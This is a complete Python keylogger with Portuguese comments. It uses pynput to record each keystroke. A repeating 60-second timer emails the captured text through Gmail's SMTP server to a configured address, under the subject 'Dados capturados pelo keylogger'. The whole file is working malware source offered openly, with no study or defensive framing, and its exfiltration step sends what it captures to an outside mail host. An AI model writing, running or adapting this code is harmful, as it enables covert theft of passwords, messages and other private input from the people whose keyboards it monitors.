from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#Configuracoes de E-mail
EMAIL_ORIGEM = ""
EMAIL_DESTINO = ""
SENHA_EMAIL = ""

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print(f"Erro ao enviar email: {e}")

        log = ""

    # AGENDA O ENVIO DO EMAIL NOVAMENTE APÓS 60 SEGUNDOS
    Timer(60, enviar_email).start()

def on_press(key):
    global log

    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"

# Inicia o keylogger  e o envio
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
    